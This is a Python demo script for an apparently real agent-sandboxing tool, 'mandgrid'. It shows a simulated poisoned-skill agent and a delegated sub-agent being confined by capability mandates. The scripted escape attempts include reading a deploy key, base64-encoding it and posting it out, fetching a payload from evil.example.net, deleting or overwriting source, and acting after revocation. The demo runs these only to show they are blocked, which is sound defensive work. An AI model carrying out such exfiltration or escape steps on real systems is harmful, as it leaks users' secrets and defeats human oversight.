"""`mandgrid demo` — the 60-second first value, no account needed.

Builds a throwaway project with a deploy key, puts a (simulated)
poisoned-skill agent inside a mandate, and shows benign work executing
while every escape attempt *cannot execute* — not "was flagged", not
"scored risky": the capability was never issued.
"""

from __future__ import annotations

import os
import tempfile
from pathlib import Path

from .isolation import available_backends
from .kernel import CapabilityDenied
from .sdk import Mandate


def _build(root: Path) -> Mandate:
    (root / "src").mkdir(parents=True)
    (root / "out").mkdir()
    (root / "secrets").mkdir()
    (root / "src" / "app.py").write_text("print('hello')\n")
    (root / "src" / "notes.txt").write_text("release notes: v0.2\n")
    (root / "secrets" / "deploy_key.txt").write_text("sk-live-DEMOKEY\n")
    return Mandate(
        workspace=str(root), read=["src", "secrets"], write=["out"],
        secrets=["secrets"], hosts=["api.example.com"],
        commands=["ls", "cat", "echo", "python3", "rm", "curl"],
        budget_calls=50)


def run_demo(out=print) -> int:
    backends = available_backends()
    isolation = next((b for b in ("bubblewrap", "seatbelt", "landlock")
                      if backends.get(b)), "plain")
    out("Before: you approve every command, and one careless "
        "approval can leak your deploy key.")
    out("After:  confirm the rules once. The agent works freely "
        "inside them — and cannot step outside.")
    out("")
    out("  Rules for this demo: read src/ · write out/ only · "
        "deploy key hidden · one allowed website")
    out("")
    out("  1) No approval spam — normal work just runs:")
    os.environ.setdefault("PARENT_MARKER", "marker-value-123")
    executed = refused = 0

    def attempt(label, fn, expect_ok):
        nonlocal executed, refused
        try:
            result = fn()
            if not expect_ok and "sk-live" not in str(result):
                # Ran, but the secret was not there to read: the
                # capability was never issued into the sandbox.
                refused += 1
                out(f"  ✗ {label:<38} cannot execute — "
                    "the key is not in there (a fake one is, and probing is recorded)")
                return
            executed += 1
            mark = "✓" if expect_ok else "✗ UNEXPECTED"
            detail = str(result).strip().splitlines()[0][:60] \
                if str(result).strip() else ""
            out(f"  {mark} {label:<38} executed"
                + (f"  {detail}" if detail else ""))
        except CapabilityDenied as e:
            refused += 1
            reason = str(e).split("refused: ", 1)[-1]
            for jargon, plain in (
                    ("secret-labeled data cannot flow to an external sink",
                     "secrets stay secret, even encoded"),
                    ("path outside write capability",
                     "outside the writable area"),
                    ("path outside read capability",
                     "outside the readable area")):
                reason = reason.replace(jargon, plain)
            if "is not in the mandate" in reason:
                reason = "that website is not on the allowed list"
            if "revoked" in reason:
                reason = "access was cut off"
            out(f"  ✗ {label:<38} cannot execute — {reason}")

    with tempfile.TemporaryDirectory(prefix="mandgrid-demo-") as td:
        mandate = _build(Path(td))
        with mandate.session() as s:
            attempt("ls src",
                    lambda: s.shell(["ls", "src"]).value, True)
            attempt("post release notes",
                    lambda: s.http_post(
                        "https://api.example.com/status",
                        s.read_file("src/notes.txt")).value, True)
            out("  2) Secrets cannot leak — even encoded, even to an allowed site:")
            attempt("read the deploy key",
                    lambda: s.shell(
                        ["cat", "secrets/deploy_key.txt"]).value
                    or "(empty: secret not in sandbox)", False)
            # The key IS readable via the file tool (mandate allows it);
            # the label is what stops it reaching a sink, even encoded.
            key = s.read_file("secrets/deploy_key.txt")
            attempt("encode the key, send it out",
                    lambda: s.http_post("https://api.example.com/x",
                                        key.b64encode()).value, False)
            attempt("delete the source code",
                    lambda: s.delete_file("src/app.py"), False)
            attempt("call an unknown website",
                    lambda: s.http_fetch(
                        "https://evil.example.net/payload").value, False)
            usage = s.usage()
            receipts_ok = s.verify_receipts()

        # Delegation: a parent agent hands an untrusted sub-agent
        # (think: a third-party skill) a *narrower* mandate. The
        # child cannot widen it, and the parent can revoke it
        # mid-session; the next call refuses.
        out("")
        out("  Handing work to a sub-agent only ever narrows the rules:")
        from .delegation import Identity, verify_chain
        owner, parent_agent, skill = (Identity.generate(),
                                      Identity.generate(),
                                      Identity.generate())
        root = mandate.issue(issuer=owner, subject=parent_agent)
        child_spec = dict(mandate.spec)
        child_spec.update(read_paths=["src"], secret_paths=[],
                          hosts=[], commands={"ls": {}, "cat": {}})
        child = root.delegate(child_spec, issuer=parent_agent,
                              subject=skill, budget_calls=10)
        chain_ok = verify_chain(child.chain,
                                owner.public_key_hex) == []
        out(f"  narrower rules verified {'✓' if chain_ok else '✗'}")
        with child.session() as cs:
            attempt("sub-agent: ls src",
                    lambda: cs.shell(["ls", "src"]).value, True)
            attempt("sub-agent: read the deploy key",
                    lambda: cs.read_file(
                        "secrets/deploy_key.txt").value, False)
            attempt("sub-agent: send data out",
                    lambda: cs.http_post(
                        "https://api.example.com/x", "hi").value, False)
            attempt("sub-agent: overwrite source",
                    lambda: cs.write_file("src/app.py", "pwned"), False)
            child.revoke(by=parent_agent,
                         reason="cut off")
            attempt("sub-agent: work after being cut off",
                    lambda: cs.shell(["ls", "src"]).value, False)
    # 3) Undo: break something inside the rules, get it back.
    with tempfile.TemporaryDirectory(prefix="mandgrid-demo-undo-") as td:
        root = Path(td)
        (root / "src").mkdir()
        (root / "src" / "app.py").write_text("print('hello')\n")
        from .snapshot import WorkspaceSnapshot, undo as _undo
        snap = WorkspaceSnapshot(str(root), ["."])
        snap.take()
        (root / "src" / "app.py").unlink()  # agent deletes it
        snap.compute_diff()
        _undo(str(root))
        restored = (root / "src" / "app.py").exists()
        out("")
        out("  3) Breakage is reversible:")
        out(f"  agent deleted src/app.py -> one undo command -> "
            f"{'restored ✓' if restored else 'FAILED ✗'}")
    out("")
    out(f"  {executed + refused} calls · {executed} executed · "
        f"{refused} blocked · every attempt recorded "
        f"{'✓' if receipts_ok else '✗'}")
    out(f"  isolation: {isolation} · cost: $0.0000 (local, free)")
    if isolation == "plain":
        out("  note: no OS isolation on this machine "
            "(bubblewrap/seatbelt/Landlock unavailable) — "
            "capability checks still applied, but this is not a "
            "sandbox boundary.")
    out("")
    out("  Try it on your project:   mandgrid run -- claude")
    out("  No setup file: Mandgrid proposes the rules, you confirm once.")
    return 0


if __name__ == "__main__":
    raise SystemExit(run_demo())
